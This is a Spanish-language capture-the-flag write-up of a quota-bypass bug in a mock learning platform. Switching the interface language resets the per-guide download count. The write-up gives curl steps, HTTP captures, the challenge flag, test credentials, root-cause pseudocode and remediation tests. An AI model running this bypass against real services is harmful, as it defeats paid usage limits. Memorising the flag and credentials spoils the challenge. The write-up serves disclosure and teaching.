# Reto 42 — Límite de descargas: Quilla Aula

**Resumen**

La regla de negocio de Quilla Aula es: «El límite es por cuenta, por guía y por periodo. Las ediciones en español y en inglés son la misma guía: cuentan para el mismo límite» (`/planes` y `/ayuda`). La aplicación incumple esa regla porque **la cuota de descarga se contabiliza por edición (`es`/`en`), no por guía**, mientras que el historial y la constancia de conciliación sí agregan todas las ediciones.

La edición que se usa para el cupo se deriva de la preferencia de interfaz `idioma_ui`, que la propia cuenta puede cambiar en `POST /preferencias`. Así, una cuenta del plan Gratuito agota sus 3 descargas en español (recibe `409` en el 4.º intento), cambia la interfaz a inglés y en «Mis guías» el contador vuelve a mostrar `3 de 3`; a continuación el servidor acepta hasta 3 descargas más en inglés de la misma guía. El resultado es **hasta 6 descargas por guía y periodo en el plan Gratuito (límite 3)** y hasta 20 en Aula+ (límite 10), es decir, el doble del cupo contratado sin cambiar de plan.

En la reproducción canónica se agotó «Plantilla de costeo» en español (3/3), se cambió a inglés y se realizó la 4.ª descarga total (`QA-D-1016`). El historial pasó a mostrar `Registradas 4 / Límite 3 / Above the plan` y generó la constancia `QA-C-2001`, que contiene la marca del reto:

**Flag/marca: `VDP{lote6_w13_nyss5h83ws6tgx}`**

- Fecha de prueba: 2026-12-21 (UTC), máquina de grupo `https://812c01668635.vpd.do` (encendida desde cero).
- Cuenta de prueba: `aprendiz@quilla-aula.test` / `Brujula-Andina-2027` (Daniela, plan Gratuito).
- Periodo vigente: 15 dic. 2026 – 14 ene. 2027. Plan Gratuito: 3 descargas por guía y periodo; Aula+: 10.
- Estado inicial verificado: `GET /descargas` en ES mostraba `101: 2 de 3`, `102: 2 de 3`, `103: 3 de 3`; `GET /historial` mostraba `101: Registradas 1`, `102: Registradas 1`, `103: 0`, sin constancias. La única descarga previa de la guía 102 (`QA-D-1012`, 18 dic. 2026) fue la que dejó el cupo en 2 de 3.

**Pasos para reproducir**

Todo el tráfico se realizó contra la copia del grupo con sesión válida y CSRF. Las cookies de sesión van redactadas por ser efímeras; el resto de peticiones/respuestas es literal de la captura.

### 1. Autenticación

```bash
BASE='https://812c01668635.vpd.do'
JAR='/home/nosedimetu/Documents/Havkaton/reto42/cookies.txt'

curl -sS -c "$JAR" "$BASE/ingresar" -o ingresar.html
CSRF=$(grep -o 'name="_csrf" value="[^"]*"' ingresar.html | tail -1 | sed 's/.*value="//;s/"//')

curl -sS -i -b "$JAR" -c "$JAR" -X POST "$BASE/ingresar" \
  --data-urlencode "_csrf=$CSRF" \
  --data-urlencode "correo=aprendiz@quilla-aula.test" \
  --data-urlencode "clave=Brujula-Andina-2027"
```

Respuesta exacta:

```http
HTTP/2 303
content-type: text/html; charset=utf-8
location: /descargas
server: gunicorn
set-cookie: quilla_sesion=<sesión-firmada>; Secure; HttpOnly; Path=/; SameSite=Lax
content-length: 207
```

### 2. Estado inicial y token CSRF

```bash
curl -sS -b "$JAR" -c "$JAR" "$BASE/descargas" -o descargas.html
CSRF=$(grep -o 'name="_csrf" value="[^"]*"' descargas.html | head -1 | sed 's/.*value="//;s/"//')

curl -sS -b "$JAR" -c "$JAR" "$BASE/historial" -o historial_inicial.html
```

Fragmentos literales del HTML inicial (`/descargas`):

```html
<tr data-guia="102">
  ...
  <span class="cupo" data-disponibles="2" data-limite="3">
  ...
  <span class="cupo__texto">2 de 3</span>
```

Fragmento literal del historial inicial (`/historial`):

```text
Historial de descargas — ... — El registro de todas tus descargas, por periodo y en todas las ediciones.
Periodo vigente 15 dic. 2026 – 14 ene. 2027
Resumen por guía
Lienzo de validación en una página   1   3   Dentro del plan
Plantilla de costeo                  1   3   Dentro del plan
Descargas: QA-D-1012 Plantilla de costeo Español 18 dic. 2026, 7:26 p. m.
```

No hay enlaces `/constancias/*` todavía.

### 3. Agotar la guía 102 («Plantilla de costeo») en español

```bash
for i in 1 2; do
  curl -sS -i -b "$JAR" -c "$JAR" -X POST "$BASE/guias/102/descargar" \
    --data-urlencode "_csrf=$CSRF"
done
```

Las dos descargas dentro del cupo devuelven `303` (recibos nuevos `QA-D-1014` y `QA-D-1015`):

```http
HTTP/2 303
content-type: text/html; charset=utf-8
location: /descargas/QA-D-1014
server: gunicorn
content-length: 227
```

```http
HTTP/2 303
content-type: text/html; charset=utf-8
location: /descargas/QA-D-1015
server: gunicorn
content-length: 227
```

El siguiente intento en español (4.ª descarga total) es rechazado correctamente:

```bash
curl -sS -i -b "$JAR" -c "$JAR" -X POST "$BASE/guias/102/descargar" \
  --data-urlencode "_csrf=$CSRF"
```

```http
HTTP/2 409
content-type: text/html; charset=utf-8
server: gunicorn
content-length: 2887
```

Cuerpo relevante (literal, HTML renderizado):

```text
Error 409
Llegaste al límite de esta guía
Ya usaste las 3 descargas de «Plantilla de costeo» que permite tu plan en este periodo (15 dic. 2026 – 14 ene. 2027).
```

Comprobación de estado tras agotar la edición española:

```bash
curl -sS -b "$JAR" -c "$JAR" "$BASE/descargas" | grep -o -E 'data-guia="[0-9]+"|data-disponibles="[0-9]+"|data-limite="[0-9]+"'
```

- `GET /descargas` (ES): `data-guia="102" data-disponibles="0" data-limite="3"` → **0 de 3**.
- `GET /historial` (ES): `Plantilla de costeo 3 3 Dentro del plan`; `data-registradas="3"`; **sin constancia**.

### 4. Cambiar la interfaz a inglés y saltar el límite

```bash
curl -sS -i -b "$JAR" -c "$JAR" -X POST "$BASE/preferencias" \
  --data-urlencode "_csrf=$CSRF" \
  --data-urlencode "idioma_ui=en" \
  --data-urlencode "volver=/descargas"
```

```http
HTTP/2 303
content-type: text/html; charset=utf-8
location: /descargas
server: gunicorn
content-length: 207
```

La página `/descargas` ahora responde en inglés y **reinicia visualmente los cupos de todas las guías**, pese a que la guía 102 tiene 3 descargas registradas en el periodo:

```bash
curl -sS -b "$JAR" -c "$JAR" "$BASE/descargas" -o descargas_en.html
```

```html
<tr data-guia="102">
  ...
  <span class="cupo" data-disponibles="3" data-limite="3">
  ...
  <span class="cupo__texto">3 of 3</span>
```

Texto literal de la página:

```text
Done: the interface is now in English.
My guides — Free plan · period Dec 15, 2026 – Jan 14, 2027
The guides' edition follows your interface language: currently English. Each download counts toward your plan's limit.
...
Costing worksheet   English   3 of 3   Download guide
```

Contradicción directa: la página dice *«Each download counts toward your plan's limit»* y el historial ya reportaba 3/3, pero «Mis guías» ofrece 3 disponibles.

### 5. Realizar la 4.ª descarga total (ruptura de la regla)

```bash
curl -sS -i -b "$JAR" -c "$JAR" -X POST "$BASE/guias/102/descargar" \
  --data-urlencode "_csrf=$CSRF"
```

```http
HTTP/2 303
content-type: text/html; charset=utf-8
location: /descargas/QA-D-1016
server: gunicorn
content-length: 227
```

El servidor aceptó la descarga `QA-D-1016` en inglés, que es la **4.ª descarga de la guía 102 en el periodo** y supera el límite 3 del plan Gratuito.

### 6. Evidencia en el historial y obtención de la marca/flag

```bash
curl -sS -b "$JAR" -c "$JAR" "$BASE/historial" -o historial_4de3.html
curl -sS -b "$JAR" -c "$JAR" "$BASE/constancias/QA-C-2001" -o constancia.html
```

`GET /historial` devuelve (literal):

```text
Download history — The record of all your downloads, by period and across all editions.
Current period Dec 15, 2026 – Jan 14, 2027
Summary by guide
Guide                          Recorded   Plan limit   Status
One-page validation canvas     1          3            Within the plan
Costing worksheet              4          3            Above the plan   Statement QA-C-2001
```

HTML exacto de la fila y la constancia:

```html
<tr data-guia="102">
  ... data-registradas="4" ... data-limite="3" ... Above the plan ...
  <a href="/constancias/QA-C-2001" data-constancia="QA-C-2001">Statement</a>
</tr>
```

```http
GET /constancias/QA-C-2001 HTTP/2
HTTP/2 200
content-type: text/html; charset=utf-8
server: gunicorn
content-length: 4139
```

Contenido literal de la constancia:

```text
QA-C-2001
Reconciliation statement
Quilla Aula checks every download against the period's record. This guide's record exceeds your plan's limit.
Account holder: Daniela Ortega Botina · aprendiz@quilla-aula.test
Plan: Free
Period: Dec 15, 2026 – Jan 14, 2027
Guide: Costing worksheet
Downloads recorded in the period: 4
Plan limit: 3
Above the plan: 1
Record by edition:
  Spanish: 3
  English: 1
Generated with download QA-D-1016 on Dec 21, 2026, 9:46 AM.
Verification code: VDP{lote6_w13_nyss5h83ws6tgx}
Keep this code: we will ask for it to review the case with you.
```

La marca del reto es, por tanto:

```text
VDP{lote6_w13_nyss5h83ws6tgx}
```

### 7. Prueba de impacto máximo (doble del cupo)

Para demostrar que el cupo se duplica y no solo se desvía una descarga, se continuó el flujo:

1. Se volvió a `idioma_ui=es` en `POST /preferencias`; `GET /descargas` mostró `102: 0 de 3`. Un nuevo `POST /guias/102/descargar` devolvió **`409`** (la cuota española está agotada).
2. Se volvió a `idioma_ui=en`; `GET /descargas` mostró `102: 2 de 3` (quedaban 2 cupos ingleses porque ya se había hecho `QA-D-1016`).
3. Dos `POST /guias/102/descargar` más en inglés devolvieron `303` con recibos `QA-D-1017` y `QA-D-1018`.
4. Un nuevo `POST /guias/102/descargar` en inglés devolvió **`409`**: `You have used the 3 downloads of “Costing worksheet” that your plan allows in this period`.
5. `GET /historial` mostró `Costing worksheet 6 3 Above the plan 3` y `data-registradas="6"`; la constancia `QA-C-2001` se actualizó a `Downloads recorded in the period: 6`, `Above the plan: 3`, `Record by edition: Spanish 3 / English 3`.

```http
POST /guias/102/descargar (EN extra #1)  -> HTTP/2 303 location: /descargas/QA-D-1017
POST /guias/102/descargar (EN extra #2)  -> HTTP/2 303 location: /descargas/QA-D-1018
POST /guias/102/descargar (EN 4.º intento) -> HTTP/2 409
```

Resultado: **6 descargas servidas para una guía cuyo límite es 3** (100 % por encima del plan), sin cambiar de plan ni pagar.

### Controles negativos realizados

- **El límite sí se aplica dentro de una misma edición:** la 4.ª descarga en español devolvió `409` («Ya usaste las 3 descargas…»). Tras completar 3 en inglés, la 4.ª en inglés también devolvió `409` («You have used the 3 downloads…»). Esto confirma que la falla no es ausencia de límite, sino partición incorrecta del contador por edición.
- **Constancia solo cuando el total supera el límite:** con 3 descargas totales (3 ES) el historial mostró `3 / 3 / Dentro del plan` y **no** existía enlace `/constancias/*`; la constancia apareció al registrarse la 4.ª descarga total (`data-registradas="4"`, `Above the plan`).
- **Enlace de archivo de un solo uso intacto:** `GET /descargas/QA-D-1016/archivo` devolvió `200` (`content-type: image/svg+xml`, `content-length: 6285`) la primera vez y `410` la segunda (`Error 410 · This link has already been used · Each download delivers its file once. If you need another copy, download the guide again from My guides: it counts toward your plan's limit.`). El bypass está en el contador de cupo, no en el enlace de entrega.
- **El cambio de idioma no cambia el plan:** `POST /preferencias` con `idioma_ui=en` devolvió `303` y la cuenta siguió siendo `Free plan`; solo se alteró el campo de edición usado para calcular disponibilidad/cupo.
- **No se tocaron otras cuentas, copias ni infraestructura del CTF.** Todas las pruebas se hicieron sobre la máquina del grupo, con una única cuenta de prueba, y la máquina se apagó y volvió a encender para partir del estado inicial.

### Causa raíz precisa

No se dispone del código fuente, pero el comportamiento observado determina de forma inequívoca la ruta y la lógica responsable:

- **Rutas afectadas:** `GET /descargas` («Mis guías») y `POST /guias/<guia_id>/descargar`.
- **Ruta de preferencia explotada:** `POST /preferencias` con el campo `idioma_ui` (`es`/`en`), que el usuario controla libremente.
- **Rutas correctas (agregadas):** `GET /historial` (`data-registradas` suma todas las ediciones: 4 y luego 6) y `GET /constancias/<codigo>` («Record by edition» evidencia el desglose `Spanish 3 / English 1` y el total agregado 4).

La lógica vulnerable efectiva es:

```text
# /descargas y POST /guias/<id>/descargar  (VULNERABLE)
edicion_actual = preferencia(uid).idioma_ui          # 'es' o 'en'
usadas = COUNT(descargas
               WHERE uid = :uid
                 AND guia_id = :guia_id
                 AND periodo = :periodo
                 AND edicion = :edicion_actual)       # <-- filtra por edición
if usadas >= limite_plan(uid):
    responder 409
si no:
    entregar/registrar descarga con edicion = edicion_actual
    disponibles = limite_plan(uid) - usadas
```

Mientras que el historial y la conciliación usan la clave correcta:

```text
# /historial y /constancias/<codigo>  (AGREGADO CORRECTO)
registradas = COUNT(descargas
                    WHERE uid = :uid
                      AND guia_id = :guia_id
                      AND periodo = :periodo)        # <-- sin filtro de edición
estado = "Above the plan" si registradas > limite_plan(uid)
```

Por tanto, la clave de cupo efectiva es `(uid, guia_id, periodo, edicion)` en lugar de `(uid, guia_id, periodo)`. La edición debe ser solo un atributo de entrega (qué archivo/idioma se sirve y queda en el recibo), nunca una dimensión independiente del cupo. Al permitir que `idioma_ui` cambie la edición, el atacante controla la clave del contador y obtiene una cuota nueva por cada edición disponible. La discrepancia entre `data-disponibles` (por edición) y `data-registradas` (agregado) es la huella exacta de esta inconsistencia.

**Impacto**

- **Impacto de negocio directo:** «las descargas son lo que la biblioteca paga a sus docentes» y el límite por plan «es parte del trato con ellos». Cada descarga extra es costo variable e incumplimiento del acuerdo. El plan Gratuito obtiene hasta **6 descargas por guía y periodo** (límite 3; 100 % extra): con sus 3 guías gratuitas, hasta **18 por cuenta y periodo** en vez de 9. Aula+ pasa de 10 a **20 por guía** y de 60 a **120 por cuenta y periodo**.
- **Erosión del modelo de suscripción:** el plan Gratuito duplica su cupo de descargas sin pagar Aula+ ($19.900/mes), reduciendo conversión y diferenciación de planes.
- **Explotación reproducible y repetible:** basta cambiar la interfaz en Preferencias y descargar; se repite cada periodo por guía/edición sin fuerza bruta ni terceros.
- **Integridad contable y de conciliación:** «Mis guías» muestra «0 de 3» mientras el historial muestra «3/3»; luego «3 de 3» disponibles en inglés con «4/3 Above the plan». La constancia es control solo detective (posterior al daño); `QA-C-2001` llegó a `Above the plan: 3` (6/3), evidenciando excesos repetidos del 100 % sin bloqueo.
- **Marca del reto:** la aplicación generó la constancia con el código `VDP{lote6_w13_nyss5h83ws6tgx}`, confirmando la ruptura de la regla.

**Remediación sugerida**

1. **Unificar la clave de cupo (causa raíz):** calcular el consumo con una sola función que ignore la edición y use `(uid, guia_id, periodo)`:
   ```sql
   SELECT COUNT(*) FROM descargas
   WHERE uid = :uid AND guia_id = :guia_id AND periodo = :periodo;
   ```
   Usar exactamente ese valor tanto en `GET /descargas` (para `disponibles = max(0, limite - usadas)`) como en la validación de `POST /guias/<id>/descargar`. La columna `edicion` se conserva únicamente para trazabilidad/entrega del archivo y para el desglose informativo de la constancia, nunca para el filtro del cupo.
2. **Cambiar la semántica de «Mis guías»:** `data-disponibles` debe ser `límite - SUM(descargas de la guía en el periodo en todas las ediciones)`. El cambio de `idioma_ui` en `POST /preferencias` no debe alterar el cupo; solo debe cambiar la edición que se entregará en la próxima descarga. Añadir una prueba que compare `disponibles + registradas == límite` con el historial para cualquier secuencia de idiomas.
3. **Enforcement atómico:** dentro de una transacción con bloqueo de fila de la cuenta/guía/periodo (o un `UPDATE ... SET usadas = usadas + 1 WHERE usadas < limite` condicional / `INSERT ... SELECT ... WHERE count < limit`), verificar e incrementar el contador en una sola operación. Devolver `409` cuando la operación condicional no afecte filas. Esto evita también condiciones de carrera (TOCTOU) si dos peticiones llegan con el último cupo disponible.
4. **Migración/consolidación:** si hay contadores por edición, consolidarlos sumando todas las ediciones por `(uid, guia_id, periodo)` y eliminar la edición de su clave; conservar las filas individuales con su edición para historial y recibos; revisar los registros ya excedidos con la constancia existente.
5. **Reforzar la conciliación:** conservar `/historial` y `/constancias/*` como control detective y alertar cuando `registradas > límite`; la constancia no debe generarse en el flujo legítimo, pero sí detectar datos inconsistentes inyectados en pruebas.
6. **Pruebas de regresión comprobables (criterios de aceptación):**
   - `test_cambio_idioma_no_reinicia_cupo`: con una cuenta límite 3 y 3 descargas totales (p. ej. 2 ES + 1 EN), hacer `idioma_ui=en`; `GET /descargas` debe mostrar `0 de 3` y `POST /guias/<id>/descargar` debe devolver `409` sin crear recibo.
   - `test_limite_total_entre_ediciones`: permitir 3 descargas combinando ES/EN (p. ej. 2 ES + 1 EN); la 4.ª en cualquier edición debe devolver `409`; `GET /historial` debe mostrar `Registradas == 3` y estado `Dentro del plan`; no debe existir `/constancias/*`.
   - `test_disponibles_consistentes`: tras cualquier secuencia de descargas y cambios de idioma, `data-disponibles` de cada guía debe ser igual a `3 - data-registradas` del historial del mismo periodo (y análogamente para Aula+ con 10).
   - `test_constancia_solo_por_encima_del_plan`: con datos normales no se genera constancia; con un fixture que inserte una descarga por encima del límite, `/constancias/<codigo>` debe mostrar el total agregado y el desglose por edición (comportamiento existente que no debe romperse).
   - `test_concurrencia_limite`: con 1 cupo restante, lanzar N `POST /guias/<id>/descargar` concurrentes; exactamente 1 debe devolver `303` y el resto `409`, sin superar el límite en base de datos.
   - `test_enlace_unico`: `GET /descargas/<recibo>/archivo` dos veces debe mantener `200` y luego `410`.
   - `test_plan_no_editable_por_preferencias`: `POST /preferencias` no debe cambiar el plan de la cuenta; solo `idioma_ui` (regresión de la superficie de ataque).

**Referencias**

- Página del reto: `https://ctf.vdp.do/vdp/challenges/44` (Reto 42 — «Límite de descargas: Quilla Aula», WEB, 200 pts).
- Regla de negocio: `GET /planes` — «El límite es por cuenta, por guía y por periodo. Las ediciones en español y en inglés son la misma guía: cuentan para el mismo límite».
- Ayuda de la aplicación: `GET /ayuda` — «Cada guía tiene edición en español y en inglés… Es la misma guía en otro idioma: cuenta para el mismo límite» y descripción de la constancia de conciliación.
- Evidencia generada en la máquina del reto: `GET /historial`, `GET /constancias/QA-C-2001`, recibos `QA-D-1014` a `QA-D-1018`, recibos previos `QA-D-1012` y `QA-D-1009`.
- CWE-840: Business Logic Errors — https://cwe.mitre.org/data/definitions/840.html
- OWASP Web Security Testing Guide, Business Logic Testing (WSTG-BUSL) — https://owasp.org/www-project-web-security-testing-guide/
- RFC 9110 §15.5.10 (409 Conflict) y §15.5.11 (410 Gone) — https://www.rfc-editor.org/rfc/rfc9110
